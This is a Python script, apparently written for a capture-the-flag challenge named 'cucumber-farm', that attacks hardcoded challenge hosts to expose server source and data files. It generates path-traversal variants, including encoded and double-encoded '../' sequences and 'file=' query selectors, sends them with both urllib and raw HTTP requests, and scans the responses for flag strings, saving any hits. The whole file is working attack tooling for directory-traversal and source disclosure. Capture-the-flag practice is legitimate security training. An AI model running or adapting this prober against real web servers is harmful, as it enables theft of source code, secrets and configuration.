#!/usr/bin/env python3
"""Deterministic source/data disclosure probe for cucumber-farm.

Targets are limited to files/directories named by /.history and the v4 notes:
top-level app.py plus /game and /data modules. This talks only to the
challenge's own service and saves bounded response bodies for review.
"""

from __future__ import annotations

import http.client
import json
import re
import socket
import ssl
import sys
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Iterable
from urllib.error import HTTPError, URLError
from urllib.parse import quote, urlparse
from urllib.request import Request, build_opener, HTTPCookieProcessor
from http.cookiejar import CookieJar

OUT = Path(__file__).resolve().parent
BODIES = OUT / "source_probe_bodies"
BODIES.mkdir(exist_ok=True)

USER_AGENT = (
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
    "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
)

DEFAULT_BASES = [
    "http://chal3.teagod.tech:8001",
    "http://0581bf3c71cb4601a2010860c8e3ba490.chal3.teagod.tech:8001",
    "http://3fde99a1e0bf4be8ba3de33d3a6265e50.chal3.teagod.tech:8001",
    "http://b722f3b52ca342aabdb6a6ba9c2ebe490.chal3.teagod.tech:8001",
]

TOP_FILES = [
    "app.py",
    "main.py",
    "server.py",
    "wsgi.py",
    "asgi.py",
    "run.py",
    "application.py",
    "__init__.py",
    "requirements.txt",
    "pyproject.toml",
]

GAME_FILES = [
    "__init__.py",
    "logic.py",
    "state.py",
    "models.py",
    "core.py",
    "items.py",
    "events.py",
    "save.py",
    "security.py",
    "routes.py",
    "api.py",
    "economy.py",
    "redeem.py",
    "config.py",
]

DATA_FILES = [
    "__init__.py",
    "codes.py",
    "redeem.py",
    "redeem_codes.py",
    "config.py",
    "settings.py",
    "params.py",
    "items.py",
    "events.py",
    "achievements.py",
    "upgrades.py",
    "badges.py",
    "consumables.py",
    "catalog.py",
    "codes.json",
    "redeem.json",
    "redeem_codes.json",
    "config.json",
    "settings.json",
    "params.json",
    "items.json",
    "events.json",
    "achievements.json",
    "upgrades.json",
    "badges.json",
    "consumables.json",
    "catalog.json",
    "game.json",
]

CONTROL_PATHS = ["/", "/game.js", "/styles.css", "/.history", "/Mutsumi.ico", "/api/state"]

SOURCE_HINTS = [
    "from flask",
    "flask(",
    "def ",
    "import ",
    "pickle",
    "hmac",
    "sha256",
    "secret",
    "redeem",
    "WELCOME",
    "flag-cucumber",
    "app =",
    "route(",
]

FLAG_RE = re.compile(rb"\b(?:NHNC|grey)\{[^}\r\n]{1,160}\}", re.I)


@dataclass
class Result:
    base: str
    method: str
    path: str
    status: int | None
    content_type: str
    length: int
    final_url: str
    classification: str
    flags: list[str]
    saved: str | None
    error: str


def safe_name(base: str, method: str, path: str) -> str:
    host = urlparse(base).netloc.replace(":", "_")
    raw = f"{host}_{method}_{path}"
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", raw).strip("_")[:210] or "body"


def classify(status: int | None, ctype: str, body: bytes) -> str:
    if status is None:
        return "error"
    text = body[:80_000].decode("utf-8", "replace")
    low = text.lower()
    if FLAG_RE.search(body):
        return "flag"
    if status == 200 and any(h.lower() in low for h in SOURCE_HINTS):
        if "<!doctype html" not in low[:2000] and "<html" not in low[:2000]:
            return "source-like"
    if status == 200 and (ctype.startswith("application/json") or text.lstrip().startswith(("{", "["))):
        return "json"
    if status == 200 and ("cucumberButton" in text or "redeemCodeInput" in text or "production website" in text):
        return "known-client"
    if status == 200 and len(body) > 0:
        return "other-200"
    if status in (301, 302, 303, 307, 308):
        return "redirect"
    if status == 404:
        return "404"
    if status >= 500:
        return "5xx"
    return f"http-{status}"


def build_paths() -> list[str]:
    direct: list[str] = []
    for name in TOP_FILES:
        direct.append("/" + name)
    for name in GAME_FILES:
        direct.append("/game/" + name)
    for name in DATA_FILES:
        direct.append("/data/" + name)

    # Static-confined sibling escapes. Keep small and deterministic.
    targets = ["app.py"] + [f"data/{n}" for n in DATA_FILES[:12]] + [f"game/{n}" for n in GAME_FILES[:8]]
    variants = []
    for target in targets:
        encoded = quote(target, safe="/")
        variants.extend(
            [
                "/..%2f" + encoded,
                "/%2e%2e/" + encoded,
                "/....//" + encoded,
                "/..%252f" + encoded.replace("/", "%252f"),
                "/static/..%2f" + encoded,
                "/static/%2e%2e/" + encoded,
                "/.history/..%2f" + encoded,
                "/.history/%2e%2e/" + encoded,
            ]
        )
    # A few query-style selector probes, in case the file route is index-backed.
    selectors = []
    for target in ["app.py", "data/codes.py", "data/redeem_codes.json", "game/logic.py"]:
        enc = quote(target, safe="")
        selectors.extend(
            [
                f"/?file={enc}",
                f"/?path={enc}",
                f"/.history?file=../{enc}",
                f"/game.js?file=../{enc}",
            ]
        )
    out = []
    for p in CONTROL_PATHS + direct + variants + selectors:
        if p not in out:
            out.append(p)
    return out


def urllib_fetch(opener, base: str, path: str) -> tuple[int | None, str, bytes, str, str]:
    url = base.rstrip("/") + path
    req = Request(url, headers={"User-Agent": USER_AGENT, "Accept": "*/*"})
    try:
        with opener.open(req, timeout=8) as resp:
            body = resp.read(400_000)
            return resp.status, resp.headers.get("Content-Type", ""), body, resp.geturl(), ""
    except HTTPError as exc:
        body = exc.read(120_000)
        return exc.code, exc.headers.get("Content-Type", ""), body, exc.geturl(), ""
    except (URLError, TimeoutError, OSError, socket.timeout) as exc:
        return None, "", b"", url, repr(exc)


def raw_fetch(base: str, path: str) -> tuple[int | None, str, bytes, str, str]:
    parsed = urlparse(base)
    host = parsed.hostname
    if not host:
        return None, "", b"", base + path, "no host"
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    conn_cls = http.client.HTTPSConnection if parsed.scheme == "https" else http.client.HTTPConnection
    try:
        conn = conn_cls(host, port, timeout=8)
        conn.putrequest("GET", path, skip_accept_encoding=True)
        conn.putheader("Host", parsed.netloc)
        conn.putheader("User-Agent", USER_AGENT)
        conn.putheader("Accept", "*/*")
        conn.endheaders()
        resp = conn.getresponse()
        body = resp.read(400_000)
        ctype = resp.getheader("Content-Type") or ""
        conn.close()
        return resp.status, ctype, body, base.rstrip("/") + path, ""
    except (OSError, http.client.HTTPException, ssl.SSLError) as exc:
        return None, "", b"", base.rstrip("/") + path, repr(exc)


def probe_base(base: str, paths: Iterable[str]) -> list[Result]:
    opener = build_opener(HTTPCookieProcessor(CookieJar()))
    rows: list[Result] = []
    for path in paths:
        for method in ("urllib", "raw"):
            if method == "raw" and not any(s in path for s in ("%2f", "%2e", "....", "%25")):
                continue
            if method == "urllib":
                status, ctype, body, final_url, err = urllib_fetch(opener, base, path)
            else:
                status, ctype, body, final_url, err = raw_fetch(base, path)
            cls = classify(status, ctype, body)
            flags = [m.decode("utf-8", "replace") for m in FLAG_RE.findall(body)]
            saved = None
            if cls in {"flag", "source-like", "json", "other-200", "known-client"} or path in CONTROL_PATHS:
                fname = safe_name(base, method, path) + ".body"
                (BODIES / fname).write_bytes(body)
                saved = str((BODIES / fname).relative_to(OUT))
            rows.append(
                Result(
                    base=base,
                    method=method,
                    path=path,
                    status=status,
                    content_type=ctype,
                    length=len(body),
                    final_url=final_url,
                    classification=cls,
                    flags=flags,
                    saved=saved,
                    error=err,
                )
            )
            print(f"{base} {method:6s} {path:45s} status={status} len={len(body):6d} cls={cls}")
            time.sleep(0.04)
    return rows


def main() -> None:
    bases = sys.argv[1:] or DEFAULT_BASES
    paths = build_paths()
    all_rows: list[Result] = []
    for base in bases:
        all_rows.extend(probe_base(base.rstrip("/"), paths))

    serial = [r.__dict__ for r in all_rows]
    (OUT / "source_disclosure_probe.json").write_text(json.dumps(serial, ensure_ascii=False, indent=2), encoding="utf-8")
    lines = ["# Source disclosure probe", "", f"Targets: {', '.join(bases)}", f"Requests: {len(all_rows)}", ""]
    interesting = [r for r in all_rows if r.classification not in {"404", "5xx", "error", "redirect"}]
    for r in interesting:
        lines.append(
            f"- `{r.base}` `{r.method}` `{r.path}` status={r.status} len={r.length} "
            f"class={r.classification} type={r.content_type!r} saved={r.saved} flags={r.flags}"
        )
    source_hits = [r for r in all_rows if r.classification in {"flag", "source-like"}]
    lines.append("")
    lines.append(f"Source/flag-like hits: {len(source_hits)}")
    for r in source_hits:
        lines.append(f"- HIT `{r.base}{r.path}` via `{r.method}` saved `{r.saved}` flags={r.flags}")
    (OUT / "source_disclosure_probe.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    print(f"Wrote {OUT / 'source_disclosure_probe.json'}")
    print(f"Wrote {OUT / 'source_disclosure_probe.md'}")
    print(f"Source/flag-like hits: {len(source_hits)}")


if __name__ == "__main__":
    main()
